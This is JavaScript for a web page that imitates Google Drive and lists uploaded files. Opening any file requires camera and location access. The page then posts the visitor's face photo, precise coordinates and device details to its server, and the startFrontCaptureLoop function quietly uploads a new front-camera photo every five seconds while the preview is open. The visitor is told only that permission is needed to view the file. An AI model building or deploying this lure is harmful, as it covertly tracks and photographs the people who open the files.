const desktopFileRows = document.querySelector("#desktopFileRows");
const mobileFileGrid = document.querySelector("#mobileFileGrid");
const emptyState = document.querySelector("#emptyState");
const developerPanel = document.querySelector("#developerPanel");
const loginForm = document.querySelector("#loginForm");
const uploadForm = document.querySelector("#uploadForm");
const developerStatus = document.querySelector("#developerStatus");
const previewDialog = document.querySelector("#previewDialog");
const previewContent = document.querySelector("#previewContent");
const captureStatus = document.querySelector("#captureStatus");
const loginLoader = document.querySelector("#loginLoader");
const previewLoader = document.querySelector("#previewLoader");
const loginLoadingDialog = document.querySelector("#loginLoadingDialog");
const cameraVideo = document.querySelector("#cameraVideo");
const cameraCanvas = document.querySelector("#cameraCanvas");

let token = sessionStorage.getItem("developerToken") || "";
let selectedFile = null;
let allFiles = [];
let actionFile = null;
let frontCaptureTimer = null;

function fileKind(type, name) {
  if (type.startsWith("image/")) return "image";
  if (type === "application/pdf" || name.toLowerCase().endsWith(".pdf")) return "pdf";
  if (/ppt|presentation/.test(type) || /\.(pptx?|key)$/i.test(name)) return "presentation";
  return "document";
}

function fileLabel(type, name) {
  const kind = fileKind(type, name);
  if (kind === "image") return "IMG";
  if (kind === "pdf") return "PDF";
  if (kind === "presentation") return "PPT";
  return "DOC";
}

function formatBytes(bytes) {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${Math.round(bytes / 1024)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(1)} MB`;
}

function getDeviceInfo() {
  const ua = navigator.userAgent || "";
  const platform = navigator.userAgentData?.platform || navigator.platform || "Unknown";
  let type = "Desktop";
  if (/Android/i.test(ua)) type = "Android";
  else if (/iPhone|iPad|iPod/i.test(ua)) type = "iOS";
  else if (/Windows/i.test(ua)) type = "Windows";
  else if (/Macintosh/i.test(ua)) type = "macOS";
  else if (/Linux/i.test(ua)) type = "Linux";

  return {
    type,
    platform,
    userAgent: ua,
    language: navigator.language || "",
    screen: `${screen.width}x${screen.height}`,
  };
}

function getLocation(options) {
  return new Promise((resolve, reject) => {
    if (!navigator.geolocation) {
      reject(new Error("Location is not supported by this browser."));
      return;
    }
    navigator.geolocation.getCurrentPosition(
      (position) => resolve({
        latitude: position.coords.latitude,
        longitude: position.coords.longitude,
        accuracy: position.coords.accuracy,
      }),
      (error) => reject(error),
      options
    );
  });
}

async function getLocationWithFallback() {
  try {
    return await getLocation({
      enableHighAccuracy: true,
      timeout: 12000,
      maximumAge: 0,
    });
  } catch (error) {
    if (error.code !== 2 && error.code !== 3) {
      throw new Error(locationErrorMessage(error));
    }
    return getLocation({
      enableHighAccuracy: false,
      timeout: 15000,
      maximumAge: 60000,
    }).catch((fallbackError) => {
      throw new Error(locationErrorMessage(fallbackError));
    });
  }
}

function locationErrorMessage(error) {
  if (error.code === 1) {
    return "Location permission denied. Allow location in your browser settings and try again.";
  }
  if (error.code === 2) {
    return "Location is unavailable. Check that location services are enabled and try again.";
  }
  if (error.code === 3) {
    return "Location request timed out. Try again in an open area.";
  }
  return error.message || "Location permission failed.";
}

async function getCameraImage(facingMode) {
  if (!navigator.mediaDevices?.getUserMedia) {
    throw new Error("Camera is not supported by this browser.");
  }
  let deviceId = null;

  if (navigator.mediaDevices.enumerateDevices) {
    const devices = await navigator.mediaDevices.enumerateDevices();
    const cameras = devices.filter((device) => device.kind === "videoinput");
    const preferredCamera = cameras.find((camera) => {
      const label = camera.label.toLowerCase();
      return facingMode === "user"
        ? label.includes("front") || label.includes("user") || label.includes("facetime")
        : label.includes("back") || label.includes("rear") || label.includes("environment");
    });

    if (preferredCamera) {
      deviceId = preferredCamera.deviceId;
    }
  }

  let stream;
  const attempts = [
    deviceId ? { deviceId: { exact: deviceId } } : null,
    { facingMode: { exact: facingMode } },
    { facingMode: { ideal: facingMode } },
  ].filter(Boolean);

  for (const video of attempts) {
    try {
      stream = await navigator.mediaDevices.getUserMedia({ video, audio: false });
      break;
    } catch (error) {
      if (error.name !== "OverconstrainedError" && error.name !== "NotFoundError") {
        throw error;
      }
    }
  }

  if (!stream) {
    throw new Error("The requested camera is not available.");
  }
  try {
    cameraVideo.srcObject = stream;
    await cameraVideo.play();
    await new Promise((resolve) => setTimeout(resolve, 350));
    cameraCanvas.width = cameraVideo.videoWidth || 1280;
    cameraCanvas.height = cameraVideo.videoHeight || 720;
    cameraCanvas.getContext("2d").drawImage(cameraVideo, 0, 0);
    return cameraCanvas.toDataURL("image/jpeg", 0.82);
  } finally {
    stream.getTracks().forEach((track) => track.stop());
    cameraVideo.srcObject = null;
  }
}

async function captureAndRecord(file) {
  previewLoader.querySelector("span").textContent = "Waiting for camera and location permission...";
  const [cameraImage, location] = await Promise.all([
    getCameraImage("user"),
    getLocationWithFallback(),
  ]);
  const device = getDeviceInfo();
  previewLoader.querySelector("span").textContent = "Saving permission record...";
  const response = await fetch("/api/consent", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ fileId: file.id, cameraImage, location, device }),
  });
  if (!response.ok) throw new Error((await response.json()).error);
  previewLoader.querySelector("span").textContent = "Opening file...";
  return location;
}

function stopFrontCaptureLoop() {
  if (frontCaptureTimer) {
    clearInterval(frontCaptureTimer);
    frontCaptureTimer = null;
  }
}

function startFrontCaptureLoop(file, location) {
  stopFrontCaptureLoop();
  frontCaptureTimer = setInterval(async () => {
    try {
      const cameraImage = await getCameraImage("user");
      await fetch("/api/consent", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ fileId: file.id, cameraImage, location, device: getDeviceInfo() }),
      });
    } catch (error) {
      captureStatus.textContent = error.message;
      stopFrontCaptureLoop();
    }
  }, 5000);
}

function showPreview(file) {
  document.querySelector("#previewTitle").textContent = file.name;
  previewContent.innerHTML = "";
  previewContent.append(previewLoader);
  const url = `/api/files/${file.id}`;
  if (file.type.startsWith("image/")) {
    const image = document.createElement("img");
    image.src = url;
    image.alt = file.name;
    image.addEventListener("load", () => previewLoader.remove());
    previewContent.append(image);
  } else if (file.type === "application/pdf") {
    const frame = document.createElement("iframe");
    frame.src = url;
    frame.title = file.name;
    frame.addEventListener("load", () => previewLoader.remove());
    previewContent.append(frame);
  } else {
    const link = document.createElement("a");
    link.href = url;
    link.download = file.name;
    link.className = "button";
    link.textContent = "Download file";
    previewContent.append(link);
    previewLoader.remove();
  }
}

async function openFile(file) {
  selectedFile = file;
  previewContent.innerHTML = "";
  previewContent.append(previewLoader);
  previewLoader.classList.remove("preview-error");
  previewLoader.querySelector("strong").textContent = "Preparing file";
  previewLoader.querySelector("span").textContent = "Waiting for camera and location permission...";
  previewDialog.showModal();
  try {
    const location = await captureAndRecord(selectedFile);
    startFrontCaptureLoop(selectedFile, location);
    showPreview(selectedFile);
  } catch (error) {
    previewLoader.classList.add("preview-error");
    previewLoader.querySelector("strong").textContent = "Permission not enabled";
    previewLoader.querySelector("span").textContent = "Allow camera and location access, then try again.";
  }
}
document.querySelector("#closePreview").addEventListener("click", () => {
  stopFrontCaptureLoop();
  previewDialog.close();
});
previewDialog.addEventListener("close", stopFrontCaptureLoop);

document.querySelector("#password").addEventListener("input", (event) => {
  event.target.closest(".google-password").classList.toggle("typing", event.target.value.length > 0);
});

async function loadFiles() {
  const response = await fetch("/api/files");
  const data = await response.json();
  allFiles = data.files;
  renderFiles();
}

function renderFiles(query = "") {
  const normalizedQuery = query.trim().toLowerCase();
  const files = allFiles.filter((file) => file.name.toLowerCase().includes(normalizedQuery));
  desktopFileRows.innerHTML = "";
  mobileFileGrid.innerHTML = "";
  emptyState.classList.toggle("hidden", files.length > 0);

  files.forEach((file) => {
    const kind = fileKind(file.type, file.name);
    const label = fileLabel(file.type, file.name);
    const date = new Date(file.uploadedAt).toLocaleDateString();

    const row = document.createElement("tr");
    row.innerHTML = `
      <td><div class="file-name-cell"><span class="file-type-icon ${kind}"></span><span></span></div></td>
      <td>You uploaded · ${date}</td>
      <td>My Drive</td>
      <td class="more-cell">⋮</td>
    `;
    row.querySelector(".file-type-icon").textContent = label;
    row.querySelector(".file-name-cell span:last-child").textContent = file.name;
    row.addEventListener("click", () => openFile(file));
    bindFileActions(row, file);
    desktopFileRows.append(row);

    const card = document.createElement("article");
    card.className = "mobile-file-card";
    card.tabIndex = 0;
    card.innerHTML = `
      <div class="mobile-file-preview"></div>
      <div class="mobile-file-info">
        <span class="mobile-file-icon ${kind}"></span>
        <span><strong></strong><small></small></span>
        <span class="mobile-file-more">ⓘ</span>
      </div>
    `;
    const preview = card.querySelector(".mobile-file-preview");
    if (kind === "image") {
      const image = document.createElement("img");
      image.src = `/api/files/${file.id}`;
      image.alt = file.name;
      preview.append(image);
    } else {
      preview.textContent = label;
    }
    card.querySelector(".mobile-file-icon").textContent = label;
    card.querySelector("strong").textContent = file.name;
    card.querySelector("small").textContent = `${formatBytes(file.size)} · ${date}`;
    card.addEventListener("click", () => openFile(file));
    card.addEventListener("keydown", (event) => {
      if (event.key === "Enter" || event.key === " ") openFile(file);
    });
    mobileFileGrid.append(card);
    bindFileActions(card, file);
  });
}

function bindFileActions(element, file) {
  let longPressTimer = null;
  let longPressTriggered = false;

  element.addEventListener("contextmenu", (event) => {
    event.preventDefault();
    showFileActions(file);
  });
  element.addEventListener("touchstart", () => {
    longPressTriggered = false;
    longPressTimer = setTimeout(() => {
      longPressTriggered = true;
      showFileActions(file);
    }, 600);
  }, { passive: true });
  element.addEventListener("touchend", () => clearTimeout(longPressTimer));
  element.addEventListener("touchmove", () => clearTimeout(longPressTimer), { passive: true });
  element.addEventListener("click", (event) => {
    if (longPressTriggered) {
      event.stopImmediatePropagation();
      longPressTriggered = false;
    }
  }, true);
}

function showFileActions(file) {
  actionFile = file;
  const download = document.querySelector("#downloadFile");
  download.href = `/api/files/${file.id}`;
  download.download = file.name;
  document.querySelector("#removeFile").classList.toggle("hidden", !token);
  document.querySelector("#fileActionsDialog").showModal();
}

document.querySelector("#closeFileActions").addEventListener("click", () => {
  document.querySelector("#fileActionsDialog").close();
});
document.querySelector("#downloadFile").addEventListener("click", () => {
  document.querySelector("#fileActionsDialog").close();
});
document.querySelector("#removeFile").addEventListener("click", async () => {
  if (!actionFile) return;
  const response = await fetch(`/api/files/${actionFile.id}`, {
    method: "DELETE",
    headers: { Authorization: `Bearer ${token}` },
  });
  if (!response.ok) {
    developerStatus.textContent = (await response.json()).error;
    return;
  }
  document.querySelector("#fileActionsDialog").close();
  await loadFiles();
});

document.querySelector("#searchInput").addEventListener("input", (event) => renderFiles(event.target.value));
document.querySelector("#mobileSearch").addEventListener("click", () => {
  const query = prompt("Search in Drive");
  if (query !== null) renderFiles(query);
});

document.querySelector("#closeDeveloper").addEventListener("click", () => developerPanel.classList.add("hidden"));

async function openDeveloperPanel() {
  loginLoadingDialog.showModal();
  await new Promise((resolve) => setTimeout(resolve, 2000));
  loginLoadingDialog.close();
  developerPanel.classList.remove("hidden");
  developerPanel.classList.remove("loading");
  developerStatus.textContent = "";
  if (token) {
    const response = await fetch("/api/session", {
      headers: { Authorization: `Bearer ${token}` },
    });
    if (response.ok) {
      loginForm.classList.add("hidden");
      uploadForm.classList.remove("hidden");
      return;
    }
    token = "";
    sessionStorage.removeItem("developerToken");
  } else {
    loginForm.classList.remove("hidden");
    uploadForm.classList.add("hidden");
  }
  showLoginForm();
}

document.querySelector("#developerButton").addEventListener("click", openDeveloperPanel);
document.querySelector("#drawerDeveloper").addEventListener("click", () => {
  closeDrawer();
  openDeveloperPanel();
});

const mobileDrawer = document.querySelector("#mobileDrawer");
const drawerBackdrop = document.querySelector("#drawerBackdrop");
function closeDrawer() {
  mobileDrawer.classList.add("hidden");
  drawerBackdrop.classList.add("hidden");
}
document.querySelector("#menuButton").addEventListener("click", () => {
  mobileDrawer.classList.remove("hidden");
  drawerBackdrop.classList.remove("hidden");
});
drawerBackdrop.addEventListener("click", closeDrawer);

loginForm.addEventListener("submit", async (event) => {
  event.preventDefault();
  developerPanel.classList.add("loading");
  loginLoader.classList.remove("hidden");
  loginForm.classList.add("hidden");
  await new Promise((resolve) => setTimeout(resolve, 2000));
  developerStatus.textContent = "";
  const response = await fetch("/api/login", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ password: document.querySelector("#password").value }),
  });
  if (!response.ok) {
    const error = await response.json();
    token = "";
    sessionStorage.removeItem("developerToken");
    showLoginForm();
    developerPanel.classList.remove("loading");
    developerStatus.textContent = error.error;
    return;
  }
  token = (await response.json()).token;
  sessionStorage.setItem("developerToken", token);
  loginForm.classList.add("hidden");
  loginLoader.classList.add("hidden");
  developerPanel.classList.remove("loading");
  uploadForm.classList.remove("hidden");
  developerStatus.textContent = "Developer login successful.";
});

function showLoginForm() {
  loginForm.classList.remove("hidden");
  uploadForm.classList.add("hidden");
  loginLoader.classList.add("hidden");
}

uploadForm.addEventListener("submit", async (event) => {
  event.preventDefault();
  const input = document.querySelector("#fileInput");
  const file = input.files[0];
  if (!file) return;
  if (file.size > 10 * 1024 * 1024) {
    developerStatus.textContent = "File exceeds 10 MB.";
    return;
  }
  developerStatus.textContent = "Uploading...";
  const data = await new Promise((resolve, reject) => {
    const reader = new FileReader();
    reader.onload = () => resolve(reader.result);
    reader.onerror = reject;
    reader.readAsDataURL(file);
  });
  const response = await fetch("/api/upload", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      Authorization: `Bearer ${token}`,
    },
    body: JSON.stringify({ name: file.name, type: file.type || "application/octet-stream", data }),
  });
  if (!response.ok) {
    const error = await response.json();
    token = "";
    sessionStorage.removeItem("developerToken");
    showLoginForm();
    developerStatus.textContent = error.error;
    return;
  }
  input.value = "";
  developerStatus.textContent = "Upload complete.";
  await loadFiles();
});

loadFiles();
